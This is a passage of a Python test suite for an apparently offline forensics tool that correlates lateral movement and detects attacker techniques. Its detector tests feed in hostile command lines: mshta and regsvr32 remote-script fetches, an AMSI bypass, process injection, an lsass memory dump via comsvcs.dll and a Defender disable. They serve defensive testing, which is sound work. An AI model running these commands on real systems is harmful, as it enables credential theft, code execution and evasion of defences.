                     if x.get("event_id") in (4624, 4625) and x.get("ts") == e["ts"]]
            assert match, f"no backing event for edge {e['source']}->{e['dest']}"
            assert e["package"]                               # names the package

    def test_shared_indicators_exist_in_each_named_host(self):
        loaded = {h["host"]: load_package(h["package"])[0] for h in self.c["hosts"]}
        for cat in ("c2", "hash", "account"):
            for s in self.c["shared_indicators"][cat]:
                for m in s["hosts"]:
                    blob = json.dumps([e for e in loaded[m["host"]].events]
                                      + loaded[m["host"]].network
                                      + loaded[m["host"]].programs
                                      + loaded[m["host"]].processes
                                      + loaded[m["host"]].shimcache).lower()
                    assert s["value"].lower() in blob, f"{s['value']} not in {m['host']}"


class TestCaseCli:
    def test_case_cli_runs_and_writes_self_contained_html(self, tmp_path):
        from typer.testing import CliRunner
        from afa.cli import app
        out = tmp_path / "case.html"
        res = CliRunner().invoke(app, ["case", "--packages", CASE, "--out", str(out)])
        assert res.exit_code == 0, res.output
        assert "WEB-01" in res.output and "DB-02" in res.output
        assert "confidence: high" in res.output
        html = out.read_text(encoding="utf-8")
        # self-contained: no external resource fetches of any kind
        for bad in ('googleapis', 'src="http', 'href="http', '@import', 'url(http', '<script'):
            assert bad not in html, f"external resource ref found: {bad}"
        # contains the required sections + inline graph
        assert "<svg" in html
        for section in ("Host graph", "Pivot chain", "Unified timeline",
                        "ATT&amp;CK rollup", "Chain of custody"):
            assert section in html

    def test_report_cli_writes_self_contained_per_host_html(self, tmp_path):
        # the per-host investigation report must be just as air-gapped as the
        # campaign report: no remote font/CDN/asset fetch when opened offline.
        from typer.testing import CliRunner
        from afa.cli import app
        out = tmp_path / "report.html"
        res = CliRunner().invoke(app, ["report", "--package", PKG, "--out", str(out)])
        assert res.exit_code == 0, res.output
        html = out.read_text(encoding="utf-8")
        for bad in ('googleapis', 'gstatic', 'src="http', 'href="http', '@import', 'url(http'):
            assert bad not in html, f"external resource ref found in per-host report: {bad}"


class TestV2BackwardCompat:
    def test_old_package_without_new_fields_still_analyzes(self):
        # the single-host sample (WEB-03) has no logon_type/src_ip/src_host fields
        ev, _ = load_package(PKG)
        assert all("src_ip" in e for e in ev.events)          # normalized in, defaulting to ""
        assert all(e["src_ip"] == "" for e in ev.events)      # absent in the old package
        recon = build_reconstruction(ev)
        assert recon["root_cause_confidence"] == "high"       # single-host analysis unchanged

    def test_egress_guard_still_blocks_remote(self, monkeypatch):
        monkeypatch.delenv("AFA_ALLOW_EGRESS", raising=False)
        with pytest.raises(EgressBlocked):
            assert_local("https://api.anthropic.com/v1/messages")


# ============================================================================
# v2.1 — calibrated correlation. A pivot is asserted only when the evidence
# supports it: a failed logon is an attempt, a fan-out is never drawn as a
# chain, built-in and computer accounts never link hosts, a shared account
# alone doesn't claim one campaign, and a logon that doesn't fit in time is
# listed for review, not asserted.
# ============================================================================
from afa.correlate import is_pivot_account
from afa.report import render_case_html

HOST_IP = {"WEB-01": "192.0.2.11", "DB-02": "192.0.2.12", "DC-01": "192.0.2.13"}


def _logon_evt(ts, dest, src, user, eid=4624, logon_type="3"):
    """A 4624/4625 on `dest` whose source is `src` (a case host name, or '')."""
    ok = "successfully logged on" if eid == 4624 else "failed to log on"
    return {"ts": ts, "event_id": eid, "channel": "Security", "computer": dest, "user": user,
            "process": "", "parent_process": "", "cmdline": "", "dst_ip": "",
            "detail": f"An account {ok}: {user} (type {logon_type}) from {src or '-'}",
            "logon_type": logon_type, "src_ip": HOST_IP.get(src, ""), "src_host": src}


def _edit_events(pkg_dir, fn):
    """Apply fn to a package's events.json (in place or by return), then re-hash."""
    epath = pkg_dir / "events.json"
    events = json.loads(epath.read_text())
    events = fn(events) or events
    epath.write_text(json.dumps(events, indent=2))
    _rehash_manifest(pkg_dir)


def _write_pkg(pkg_dir, host, files, case_id="IR-TEST-01"):
    """Write a minimal, custody-valid collection package."""
    pkg_dir.mkdir(parents=True, exist_ok=True)
    entries = []
    for name, data in files.items():
        p = pkg_dir / name
        p.write_text(json.dumps(data, indent=2))
        entries.append({"name": name, "count": len(data),
                        "sha256": _hashlib.sha256(p.read_bytes()).hexdigest().upper()})
    (pkg_dir / "manifest.json").write_text(json.dumps(
        {"case_id": case_id, "operator": "test", "collector_version": "2.0.0", "profile": "quick",
         "host": {"computer": host}, "collected_at": "2026-05-02T12:00:00Z", "files": entries},
        indent=2))


def _payload_proc(host, name, ts, user):
    return {"pid": 4100, "ppid": 1, "name": name, "path": f"C:\\Users\\Public\\{name}",
            "cmdline": f"C:\\Users\\Public\\{name}", "user": f"{host}\\{user}",
            "created": ts, "hash": ""}


class TestPivotAccountFilter:
    def test_builtin_and_computer_accounts_are_not_pivot_accounts(self):
        for name in ("NT AUTHORITY\\SYSTEM", "LOCAL SERVICE", "NETWORK SERVICE",
                     "ANONYMOUS LOGON", "CORP\\WEB-01$", "Window Manager\\DWM-1",
                     "Font Driver Host\\UMFD-0", "-", ""):
            assert not is_pivot_account(name), name

    def test_real_accounts_are_pivot_accounts(self):
        for name in ("svc_backup", "CORP\\jsmith", "Administrator"):
            assert is_pivot_account(name), name


class TestPivotCalibration:
    def test_failed_logon_is_an_attempt_not_a_pivot(self, tmp_path):
        dst = _copy_case(tmp_path)
        # failed logons from WEB-01 against both other hosts, as 'administrator'
        _edit_events(dst / "db-02", lambda ev: ev + [
            _logon_evt("2026-05-02T09:25:00Z", "DB-02", "WEB-01", "administrator", eid=4625)])
        _edit_events(dst / "dc-01", lambda ev: ev + [
            _logon_evt("2026-05-02T09:20:00Z", "DC-01", "WEB-01", "administrator", eid=4625)])
        c = correlate_case(dst)
        pairs = {(e["source"], e["dest"]) for e in c["directed_edges"]}
        assert pairs == {("WEB-01", "DB-02"), ("DB-02", "DC-01")}     # no WEB-01 -> DC-01 pivot
        assert [(e["source"], e["dest"]) for e in c["failed_logons"]] == [
            ("WEB-01", "DC-01"), ("WEB-01", "DB-02")]                 # kept, time-ordered
        assert all(e["outcome"] == "failed" for e in c["failed_logons"])
        assert [s["to"] for s in c["pivot_chain"]] == ["WEB-01", "DB-02", "DC-01"]
        assert "WEB-01 -> DC-01" not in c["root_cause"]
        assert any("failed logon attempt" in n for n in c["notes"])
        # 'administrator' was only attempted on both hosts, never used: not a shared account
        assert "administrator" not in {s["value"] for s in c["shared_indicators"]["account"]}

    def test_fan_out_is_not_rendered_as_a_chain(self, tmp_path):
        dst = _copy_case(tmp_path)

        def repoint(ev):   # DC-01 is now reached FROM WEB-01, not from DB-02
            for e in ev:
                if e["event_id"] == 4624 and e.get("src_host") == "DB-02":
                    e.update(src_host="WEB-01", src_ip=HOST_IP["WEB-01"],
                             detail=e["detail"].replace("DB-02", "WEB-01"))
        _edit_events(dst / "dc-01", repoint)
        c = correlate_case(dst)
        hops = [(s["from"], s["to"]) for s in c["pivot_chain"] if s["kind"] == "pivot"]
        assert hops == [("WEB-01", "DB-02"), ("WEB-01", "DC-01")]
        assert "DB-02 -> DC-01" not in c["root_cause"]                 # no invented hop
        assert "WEB-01 -> DB-02" in c["root_cause"] and "WEB-01 -> DC-01" in c["root_cause"]

    def test_builtin_and_computer_accounts_never_pivot_or_link(self, tmp_path):
        dst = _copy_case(tmp_path)
        for d, host in (("db-02", "DB-02"), ("dc-01", "DC-01")):
            _edit_events(dst / d, lambda ev, host=host: ev + [
                _logon_evt("2026-05-02T09:05:00Z", host, "WEB-01", "CORP\\WEB-01$"),
                _logon_evt("2026-05-02T09:06:00Z", host, "WEB-01", "ANONYMOUS LOGON"),
                _logon_evt("2026-05-02T09:07:00Z", host, "", "NT AUTHORITY\\SYSTEM", logon_type="5"),
            ])
        c = correlate_case(dst)
        pairs = {(e["source"], e["dest"]) for e in c["directed_edges"]}
        assert pairs == {("WEB-01", "DB-02"), ("DB-02", "DC-01")}     # unchanged
        assert {s["value"] for s in c["shared_indicators"]["account"]} == {"svc_backup"}
        assert len(c["ignored_logons"]) == 4                          # machine + anonymous, x2 hosts
        assert all(e["reason"] == "built-in or computer account" for e in c["ignored_logons"])
        assert any("built-in or computer accounts" in n for n in c["notes"])

    def test_shared_account_alone_does_not_claim_one_campaign(self, tmp_path):
        case = tmp_path / "admin-case"
        for host, ip in (("APP-01", "192.0.2.21"), ("APP-02", "192.0.2.22")):
            rdp = _logon_evt("2026-05-02T08:00:00Z", host, "JUMP-09", "CORP\\jsmith", logon_type="10")
            rdp["src_ip"] = "192.0.2.99"                              # a jump box outside the case
            _write_pkg(case / host.lower(), host, {
                "events.json": [rdp],
                "network.json": [{"proto": "tcp", "local": f"{ip}:3389", "remote": "192.0.2.99:50000",
                                  "state": "Established", "pid": 900, "process": "svchost.exe"}],
            })
        c = correlate_case(case)
        assert [s["value"] for s in c["shared_indicators"]["account"]] == ["jsmith"]
        assert c["directed_edges"] == []
        assert c["confidence"] == "low"                               # an admin account is not a campaign
        assert "does not show one campaign" in c["root_cause"]

    def test_entry_time_is_when_the_attack_began(self):
        c = correlate_case(CASE)
        # the browser download on WEB-01, not merely its first logged event (09:12)
        assert c["entry_ts"] == "2026-05-02T09:10:00Z"
        assert c["pivot_chain"][0]["kind"] == "entry"
        assert c["pivot_chain"][0]["ts"] == "2026-05-02T09:10:00Z"

    def test_logon_before_source_compromise_is_listed_not_asserted(self, tmp_path):
        dst = _copy_case(tmp_path)
        # routine admin logon DC-01 -> WEB-01 at 08:30, long before DC-01 was compromised
        _edit_events(dst / "web-01", lambda ev: ev + [
            _logon_evt("2026-05-02T08:30:00Z", "WEB-01", "DC-01", "CORP\\itadmin")])
        c = correlate_case(dst)
        assert c["entry_host"] == "WEB-01"                            # its own download explains it
        assert [s["to"] for s in c["pivot_chain"]] == ["WEB-01", "DB-02", "DC-01"]
        assert [(e["source"], e["dest"]) for e in c["off_path_logons"]] == [("DC-01", "WEB-01")]
        edge = next(e for e in c["directed_edges"] if e["source"] == "DC-01")
        assert edge["on_attack_path"] is False
        assert "DC-01 -> WEB-01" not in c["root_cause"]
        html = render_case_html(c)
        assert "Other host-to-host logons" in html and "off path" in html

    def test_entry_walks_back_through_the_logon_that_explains_it(self, tmp_path):
        # SRV-01 runs a payload a minute after a logon FROM WKS-07; WKS-07's own
        # artifacts show nothing malicious (wiped, or never collected in depth)
        case = tmp_path / "walkback"
        _write_pkg(case / "wks-07", "WKS-07", {
            "events.json": [_logon_evt("2026-05-02T08:00:00Z", "WKS-07", "", "alice", logon_type="2")],
            "network.json": [{"proto": "tcp", "local": "192.0.2.31:49800", "remote": "192.0.2.41:445",
                              "state": "Established", "pid": 4, "process": "System"}],
        })
        logon = _logon_evt("2026-05-02T09:00:00Z", "SRV-01", "WKS-07", "svc_x")
        logon["src_ip"] = "192.0.2.31"
        _write_pkg(case / "srv-01", "SRV-01", {
            "events.json": [logon],
            "processes.json": [_payload_proc("SRV-01", "payload.exe", "2026-05-02T09:01:00Z", "svc_x")],
            "network.json": [{"proto": "tcp", "local": "192.0.2.41:445", "remote": "192.0.2.31:49800",
                              "state": "Established", "pid": 4, "process": "System"}],
        })
        c = correlate_case(case)
        assert c["entry_host"] == "WKS-07"
        assert c["entry_ts"] == "2026-05-02T09:00:00Z"               # the first pivot out of it
        assert [(s["from"], s["to"]) for s in c["pivot_chain"]] == [(None, "WKS-07"), ("WKS-07", "SRV-01")]
        assert c["confidence"] == "medium"                            # entry's own compromise unproven
        assert any("No malicious execution was found on WKS-07" in n for n in c["notes"])

    def test_unreached_compromised_host_is_flagged_not_absorbed(self, tmp_path):
        dst = _copy_case(tmp_path)
        _write_pkg(dst / "hr-05", "HR-05", {
            "events.json": [{"ts": "2026-05-02T11:00:00Z", "event_id": 4688, "channel": "Security",
                             "computer": "HR-05", "user": "", "process": "invoice.exe",
                             "parent_process": "", "cmdline": "C:\\Users\\Public\\invoice.exe",
                             "dst_ip": "", "detail": "payload executed"}],
            "processes.json": [_payload_proc("HR-05", "invoice.exe", "2026-05-02T11:00:00Z", "mlee")],
            "network.json": [{"proto": "tcp", "local": "192.0.2.15:51111", "remote": "198.51.100.9:443",
                              "state": "Established", "pid": 4100, "process": "invoice.exe"}],
        }, case_id="IR-2026-045")
        c = correlate_case(dst)
        assert c["entry_host"] == "WEB-01"
        assert c["other_footholds"] == ["HR-05"]
        assert "HR-05" not in [s["to"] for s in c["pivot_chain"]]
        assert c["confidence"] == "medium"                            # one entry no longer explains all
        assert any("HR-05" in n and "second entry point" in n for n in c["notes"])

    def test_case_html_shows_failed_attempts_and_hop_count(self, tmp_path):
        dst = _copy_case(tmp_path)
        _edit_events(dst / "dc-01", lambda ev: ev + [
            _logon_evt("2026-05-02T09:20:00Z", "DC-01", "WEB-01", "administrator", eid=4625)])
        html = render_case_html(correlate_case(dst))
        assert "Failed logon attempts" in html
        assert "2 attack-path hops" in html
        assert "lateral-movement edges" not in html


# ============================================================================
# Detection Depth — fileless / LOLBin / lineage / anti-forensics / deleted-MFT.
# Each detector is deterministic, carries provenance (host + event/artifact), is
# air-gapped (base64 decode is local; the LOLBin ruleset is static in-repo), and
# is wired into ATT&CK + root cause. Tests prove it finds the real artifact AND
# stays quiet on its absence, exactly like the rest of the suite.
# ============================================================================
from afa.tools import (analyze_command_intent, detect_lineage_anomalies, detect_lolbins,
                       detect_timestomping)

# event keys the strict ATT&CK rules index directly; an inline event must carry them.
_EK = ("ts", "event_id", "channel", "computer", "user", "process", "parent_process",
       "cmdline", "dst_ip", "detail")


def _evt(**kw):
    base = {k: "" for k in _EK}
    base["event_id"] = 0
    base.update(kw)
    return base


def _ev_cmd(cmdline, process="", parent="", **kw):
    """An Evidence carrying a single 4688 command-line event (all keys present)."""
    return Evidence(host_name="EVAS-1", events=[_evt(
        event_id=4688, computer="EVAS-1", ts="2026-05-02T10:00:00Z",
        process=process, parent_process=parent, cmdline=cmdline, detail="")])


class TestLolbinDetection:
    def test_certutil_download_detected_from_sample(self):
        ev, _ = load_package(PKG)
        r = detect_lolbins(ev)
        certutil = [i for i in r["items"] if i["binary"] == "certutil"]
        assert certutil and "T1105" in certutil[0]["techniques"]
        assert "198.51.100.23" in certutil[0]["command"]      # provenance: the real cmdline
        assert "WEB-03" in certutil[0]["provenance"] and "event 4688" in certutil[0]["provenance"]

    def test_mshta_and_regsvr32_squiblydoo(self):
        mshta = detect_lolbins(_ev_cmd("mshta.exe http://198.51.100.50/a.hta", "mshta.exe"))
        assert mshta["items"][0]["binary"] == "mshta" and "T1218.005" in mshta["items"][0]["techniques"]
        sq = detect_lolbins(_ev_cmd('regsvr32 /s /u /i:http://198.51.100.50/a.sct scrobj.dll', "regsvr32.exe"))
        techs = sq["items"][0]["techniques"]
        assert "T1218.010" in techs and "T1105" in techs      # squiblydoo + remote fetch

    def test_lolbin_mapped_into_attack_matrix(self):
        ids = {t["id"] for t in map_attack(load_package(PKG)[0])["techniques"]}
        assert {"T1105", "T1140"} <= ids                       # certutil download + decode/deobf

    def test_clean_signed_binary_use_is_not_flagged(self):
        # certutil used benignly (no urlcache/decode/http) must not trip the rule
        assert detect_lolbins(_ev_cmd("certutil.exe -hashfile C:\\Windows\\notepad.exe SHA256"))["count"] == 0
        assert detect_lolbins(Evidence(host_name="CLEAN"))["count"] == 0


class TestCommandIntentDeobfuscation:
    def test_encodedcommand_is_decoded_and_classified(self):
        ev, _ = load_package(PKG)
        r = analyze_command_intent(ev)
        assert r["decoded_count"] >= 1
        cradle = [i for i in r["items"] if "download_cradle" in i["intent"] and i["decoded"]]
        assert cradle, "the -EncodedCommand cradle should decode and classify"
        c = cradle[0]
        assert "downloadstring" in c["decoded"].lower() and "198.51.100.23" in c["decoded"]
        assert c["obfuscated"] and "base64-encoded command" in c["obfuscation"]
        assert "T1140" in c["techniques"] and "T1105" in c["techniques"]
        assert "WEB-03" in c["provenance"]

    def test_intent_maps_to_deobfuscation_and_obfuscation_techniques(self):
        ids = {t["id"] for t in map_attack(load_package(PKG)[0])["techniques"]}
        assert {"T1027", "T1140"} <= ids

    def test_amsi_bypass_and_injection_intent(self):
        amsi = analyze_command_intent(_ev_cmd(
            "powershell [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", "powershell.exe"))
        assert any("T1562.001" in i["techniques"] for i in amsi["items"])
        inj = analyze_command_intent(_ev_cmd(
            "powershell $x=VirtualAlloc(0,0x1000,0x3000,0x40); WriteProcessMemory(...)", "powershell.exe"))
        assert any("T1055" in i["techniques"] for i in inj["items"])

    def test_clean_command_no_false_positive(self):
        assert analyze_command_intent(_ev_cmd("ipconfig /all", "ipconfig.exe"))["count"] == 0
        assert analyze_command_intent(_ev_cmd("cmd /c dir C:\\Users", "cmd.exe"))["count"] == 0


class TestLineageAnomalies:
    def test_office_spawning_powershell_is_flagged(self):
        ev = _ev_cmd("powershell -enc AAAA", "powershell.exe", parent="winword.exe")
        r = detect_lineage_anomalies(ev)
        assert r["count"] == 1
        assert "T1566.001" in r["items"][0]["techniques"]
        assert "winword.exe" in r["items"][0]["provenance"] and "EVAS-1" in r["items"][0]["provenance"]

    def test_web_server_spawning_shell_in_sample(self):
        ev, _ = load_package(PKG)                              # WEB-03 has w3wp.exe -> cmd.exe
        r = detect_lineage_anomalies(ev)
        ws = [i for i in r["items"] if i["parent"] == "w3wp.exe"]
        assert ws and "T1059.003" in ws[0]["techniques"]

    def test_lsass_access_is_credential_dumping(self):
        ev = _ev_cmd("rundll32.exe C:\\windows\\system32\\comsvcs.dll, MiniDump 624 lsass.dmp full",
                     "rundll32.exe")
        r = detect_lineage_anomalies(ev)
        assert any("T1003.001" in i["techniques"] for i in r["items"])

    def test_normal_lineage_is_not_flagged(self):
        ev = Evidence(host_name="N", processes=[
            {"pid": 10, "ppid": 4, "name": "explorer.exe", "path": "", "cmdline": "explorer.exe"},
            {"pid": 11, "ppid": 10, "name": "chrome.exe", "path": "", "cmdline": "chrome.exe"}])
        assert detect_lineage_anomalies(ev)["count"] == 0


class TestAntiForensicsDeepened:
    def test_vss_usn_and_log_clear_each_flagged_and_mapped(self):
        ev, _ = load_package(PKG)
        af = detect_antiforensics(ev)
        labels = {i["label"] for i in af["items"]}
        assert any("VSS shadow-copy deletion" == l for l in labels)
        assert any("USN change-journal deletion" == l for l in labels)
        assert any("cleared" in l.lower() for l in labels)
        # provenance: every finding names its source row
        assert all(i["provenance"] for i in af["items"])
        ids = {t["id"] for t in map_attack(ev)["techniques"]}
        assert {"T1490", "T1070", "T1070.001"} <= ids          # recovery-inhibit, USN, log-clear

    def test_defender_tampering_mapped(self):
        ids = {t["id"] for t in map_attack(load_package(PKG)[0])["techniques"]}
        assert "T1562.001" in ids
        r = detect_antiforensics(_ev_cmd(
            "powershell Set-MpPreference -DisableRealtimeMonitoring $true", "powershell.exe"))
        assert any("T1562.001" in i["techniques"] for i in r["items"])

    def test_blind_spot_window_reported_into_rootcause_gaps(self):
        recon = build_reconstruction(load_package(PKG)[0])
        gaps = recon["gaps"]
        assert any("Visibility gap" in g and "before this are unavailable" in g for g in gaps)
        assert any("Shadow Copies were deleted" in g for g in gaps)
        assert any("USN change journal was deleted" in g for g in gaps)

    def test_clean_host_has_no_antiforensics(self):
        assert detect_antiforensics(Evidence(host_name="CLEAN"))["count"] == 0


class TestTimestompDetection:
    def test_si_before_fn_is_flagged(self):
        ev, _ = load_package(PKG)
        r = detect_timestomping(ev)
        assert r["count"] == 1
        item = r["items"][0]
        assert item["path"].lower().endswith("update.sys")
        assert any("precedes FN-created" in why for why in item["reasons"])
        assert "T1070.006" in item["techniques"]
        assert "update.sys" in item["provenance"]

    def test_normal_row_is_not_flagged(self):
        ev = Evidence(host_name="N", filesystem=[{
            "path": "C:\\x.txt", "name": "x.txt",
            "created": "2026-05-02T09:00:00Z", "modified": "2026-05-02T09:00:00Z",
            "fn_created": "2026-05-02T09:00:00Z", "fn_modified": "2026-05-02T09:00:00Z"}])
        assert detect_timestomping(ev)["count"] == 0

    def test_absent_fn_timestamps_no_crash_no_false_positive(self):
        # rows without $FILE_NAME (0x30) data — older packages / generic listing
        ev = Evidence(host_name="N", filesystem=[{
            "path": "C:\\Users\\Public\\evil.exe", "name": "evil.exe",
            "created": "2009-01-01T00:00:00Z", "modified": "2009-01-01T00:00:00Z"}])
        assert detect_timestomping(ev)["count"] == 0           # cannot compare -> skip, no FP
        assert "T1070.006" not in {t["id"] for t in map_attack(ev)["techniques"]}

    def test_timestomp_mapped_and_in_rootcause_gaps(self):
        recon = build_reconstruction(load_package(PKG)[0])
        assert "T1070.006" in {t["id"] for t in map_attack(load_package(PKG)[0])["techniques"]}
        assert any("Timestomping detected" in g for g in recon["gaps"])


class TestDeletedMftRecords:
    def test_inuse_false_record_is_flagged_deleted(self):
        ev, _ = load_package(PKG)
        ft = filesystem_timeline(ev)
        assert ft["deleted_count"] >= 1
        del_paths = [d["path"] for d in ft["deleted_suspicious"]]
        assert any(p.lower().endswith("stage2.exe") for p in del_paths)
        # tied to anti-forensics (file deletion) in the ATT&CK matrix
        assert "T1070.004" in {t["id"] for t in map_attack(ev)["techniques"]}
        # and surfaced as a deleted-dropper IOC + gap in root cause
        recon = build_reconstruction(ev)
        assert any("stage2.exe" in p for p in recon["iocs"]["suspicious_paths"])
        assert any("Deleted $MFT record" in g for g in recon["gaps"])

    def test_inuse_column_parsed_from_mftecmd_csv(self, tmp_path):
        p = tmp_path / "mft.csv"
        p.write_text("ParentPath,FileName,Created0x10,Created0x30,FileSize,InUse\n"
                     "C:\\Users\\Public,gone.exe,2026-05-02 09:11:50,2026-05-02 09:11:50,4096,False\n"
                     "C:\\Users\\Public,here.exe,2026-05-02 09:11:50,2026-05-02 09:11:50,4096,True\n")
        rows = normalize_mft(p)
        gone = next(r for r in rows if r["name"] == "gone.exe")
        here = next(r for r in rows if r["name"] == "here.exe")
        assert gone["deleted"] is True and here["deleted"] is False
        assert gone["fn_created"].startswith("2026-05-02T09:11")   # 0x30 carried through

    def test_absent_inuse_defaults_to_not_deleted(self, tmp_path):
        p = tmp_path / "mft.csv"
        p.write_text("ParentPath,FileName,Created0x10,FileSize\n"
                     "C:\\Users\\Public,x.exe,2026-05-02 09:11:50,4096\n")
        rows = normalize_mft(p)
        assert rows[0]["deleted"] is False                     # no InUse column -> default False
        assert rows[0]["fn_created"] == ""                     # no 0x30 -> empty, no crash


class TestDetectionDepthProvenanceAndGrounding:
    def test_every_detector_finding_carries_provenance(self):
        ev, _ = load_package(PKG)
        for tool in (detect_lolbins, analyze_command_intent, detect_lineage_anomalies,
                     detect_timestomping, detect_antiforensics):
            for item in tool(ev)["items"]:
                assert item.get("provenance"), f"{tool.__name__} finding lacks provenance"

    def test_new_tools_are_registered_for_the_agent(self):
        from afa.tools import tool_names, tool_specs
        names = set(tool_names())
        assert {"detect_lolbins", "analyze_command_intent", "detect_lineage_anomalies",
                "detect_timestomping"} <= names
        spec_names = {s["function"]["name"] for s in tool_specs()}
        assert "detect_lolbins" in spec_names

    def test_offline_planner_routes_to_new_detectors_and_stays_grounded(self):
        p = OfflinePlanner()
        for q, tool in [("Was there any LOLBin / certutil abuse?", "detect_lolbins"),
                        ("Decode the obfuscated PowerShell command", "analyze_command_intent"),
                        ("Any anomalous process lineage?", "detect_lineage_anomalies"),
                        ("Was any file timestomped?", "detect_timestomping"),
                        ("Did they delete shadow copies?", "detect_antiforensics")]:
            a = p.investigate(q, load_package(PKG)[0])
            assert a.grounded and any(t.name == tool for t in a.tool_calls), q

    def test_clean_host_yields_none_of_the_new_techniques(self):
        ids = {t["id"] for t in map_attack(Evidence(host_name="CLEAN-DD"))["techniques"]}
        new = {"T1218", "T1218.005", "T1218.010", "T1047", "T1140", "T1027", "T1055",
               "T1490", "T1070", "T1070.004", "T1070.006", "T1566.001", "T1003.001"}
        assert not (new & ids)


class TestDetectionDepthBackwardCompat:
    def test_package_without_scriptblocks_or_fn_still_analyzes(self):
        # a minimal package: no 4104 logs, no FN timestamps, no InUse column
        ev = Evidence(
            host_name="OLD-1",
            events=[_evt(event_id=4688, computer="OLD-1", ts="2026-01-01T00:00:00Z",
                         process="cmd.exe", cmdline="cmd /c whoami")],
            filesystem=[{"path": "C:\\Users\\Public\\a.exe", "name": "a.exe",
                         "created": "2026-01-01T00:00:00Z", "modified": "2026-01-01T00:00:00Z"}])
        # detectors degrade gracefully — fewer findings, never a crash
        assert detect_timestomping(ev)["count"] == 0
        assert filesystem_timeline(ev)["deleted_count"] == 0
        assert analyze_command_intent(ev)["count"] == 0
        recon = build_reconstruction(ev)                       # must not raise
        assert "gaps" in recon
        build_brief(ev)                                        # must not raise

    def test_egress_guard_unaffected_by_detection_depth(self, monkeypatch):
        monkeypatch.delenv("AFA_ALLOW_EGRESS", raising=False)
        with pytest.raises(EgressBlocked):
            assert_local("https://evil.example.test/exfil")


# ============================================================================
# v2.1 — grounded Q&A across the whole case. The case tools follow the tools.py
# contract (deterministic, provenance on every result); the offline case planner
# routes a question to them and answers only from what they return; a local
# model drives the same tools through the shared agent loop. Nothing leaves the
# host.
# ============================================================================
from typer.testing import CliRunner as _CliRunner

from afa.case_tools import (CASE_SYSTEM, case_dispatch, case_find_indicator, case_tool_names,
                            case_tool_specs)
from afa.correlate import open_case
from afa.models import Answer
from afa.providers import CaseOfflinePlanner
from afa.report import render_terminal

C2_IP = "203.0.113.45"
DROPPER_SHA1 = "A94A8FE5CCB19BA61C4C0873D391E987982FBBD3"


class TestCaseFindIndicator:
    def setup_method(self):
        self.case = open_case(CASE)

    def test_c2_found_on_every_host_with_package_provenance(self):
        r = case_find_indicator(self.case, C2_IP)
        assert r["host_count"] == 3
        assert set(r["hosts_searched"]) == {"WEB-01", "DB-02", "DC-01"}
        for hit in r["items"]:
            assert hit["package"] and hit["artifact"].endswith(".json")
            assert C2_IP in hit["what"]

    def test_hash_spread_is_ordered_by_first_seen(self):
        r = case_find_indicator(self.case, DROPPER_SHA1.lower())        # case-insensitive
        assert [b["host"] for b in r["by_host"]] == ["WEB-01", "DB-02", "DC-01"]
        assert r["by_host"][0]["first_seen"] == "2026-05-02T09:12:30Z"   # programs.json first_run

    def test_ip_matches_whole_address_only(self):
        assert case_find_indicator(self.case, "192.0.2.1")["host_count"] == 0   # not 192.0.2.11
        hosts = {b["host"] for b in case_find_indicator(self.case, "192.0.2.11")["by_host"]}
        # WEB-01's own address, DB-02's logon from it, DC-01's ticket requests from it
        assert hosts == {"WEB-01", "DB-02", "DC-01"}

    def test_absent_indicator_is_clean(self):
        r = case_find_indicator(self.case, "evil-not-here.test")
        assert r["count"] == 0 and r["by_host"] == []

    def test_filesystem_times_never_set_first_seen(self, tmp_path):
        # a timestomped $SI create time must not make a file look older than it is
        dst = _copy_case(tmp_path)
        fpath = dst / "web-01" / "filesystem.json"
        rows = json.loads(fpath.read_text())
        rows.append({"path": "C:\\Windows\\System32\\drivers\\stomp.sys", "name": "stomp.sys",
                     "created": "2009-07-14T01:00:00Z", "modified": "2009-07-14T01:00:00Z",
                     "mft_modified": "2026-05-02T09:20:00Z", "size": 1, "is_directory": False})
        fpath.write_text(json.dumps(rows, indent=2))
        _rehash_manifest(dst / "web-01")
        r = case_find_indicator(open_case(dst), "stomp.sys")
        assert r["host_count"] == 1 and r["by_host"][0]["first_seen"] == ""
        assert r["items"][0]["when"].startswith("2009")                  # still shown per hit


class TestCaseTools:
    def setup_method(self):
        self.case = open_case(CASE)

    def test_registry_specs_and_dispatch(self):
        names = set(case_tool_names())
        assert names == {"case_overview", "case_lateral_movement", "case_clocks", "case_shared_indicators",
                         "case_host_ranking", "case_rare_items", "case_live_memory", "case_process_memory", "case_lsass", "case_volatile", "case_hunt", "case_targets", "case_containment", "case_blocklist", "case_name_records", "case_vcenter", "case_vpn", "case_esxi", "case_linux", "case_find_indicator", "case_timeline", "case_attack", "case_coverage",
                         "case_sysmon", "case_ioc_sweep", "case_auto_sweep", "case_host_findings",
                         "case_event_source"}
        assert {s["function"]["name"] for s in case_tool_specs()} == names
        assert "error" in case_dispatch("nope", {}, self.case)
        assert "error" in case_dispatch("case_find_indicator", {"bogus": 1}, self.case)

    def test_unknown_host_is_an_error_not_a_guess(self):
        assert "error" in case_dispatch("case_host_findings", {"host": "FS-99"}, self.case)
        assert "error" in case_dispatch("case_timeline", {"host": "FS-99"}, self.case)

    def test_host_findings_add_how_the_case_reached_it(self):
        r = case_dispatch("case_host_findings", {"host": "dc-01"}, self.case)  # case-insensitive
        assert r["host"] == "DC-01" and not r["is_entry"]
        assert [(s["from"], s["ts"]) for s in r["reached_by"]] == [("DB-02", "2026-05-02T09:50:00Z")]
        assert case_dispatch("case_host_findings", {"host": "WEB-01"}, self.case)["is_entry"]

    def test_timeline_filters(self):
        r = case_dispatch("case_timeline", {"host": "DB-02"}, self.case)
        assert r["count"] == 9 and {i["host"] for i in r["items"]} == {"DB-02"}
        r = case_dispatch("case_timeline", {"around": "2026-05-02T09:50:00Z", "minutes": 2}, self.case)
        # both ends of the WinRM pivot: DB-02's 4648 a second before DC-01's 4624
        ends = [(i["host"], i["event_id"]) for i in r["items"] if i["event_id"] in (4648, 4624)]
        assert ends == [("DB-02", 4648), ("DC-01", 4624)]


class TestCaseOfflinePlanner:
    def setup_method(self):
        self.case = open_case(CASE)

    def _ask(self, q):
        return CaseOfflinePlanner().investigate(q, self.case)

    def test_routes_questions_to_the_right_case_tool(self):
        expect = {
            "Where else does 203.0.113.45 appear?": ["case_find_indicator"],
            "How did the attacker move between hosts?": ["case_lateral_movement"],
            "Which host was patient zero?": ["case_overview"],
            "What happened on DC-01?": ["case_host_findings"],
            "What do the hosts have in common?": ["case_shared_indicators"],
            "Show the timeline for DB-02": ["case_timeline"],
            "Map the case to MITRE ATT&CK": ["case_attack"],
            "Where did svc_backup log on?": ["case_find_indicator", "case_lateral_movement"],
        }
        for q, tools in expect.items():
            assert [c.name for c in self._ask(q).tool_calls] == tools, q

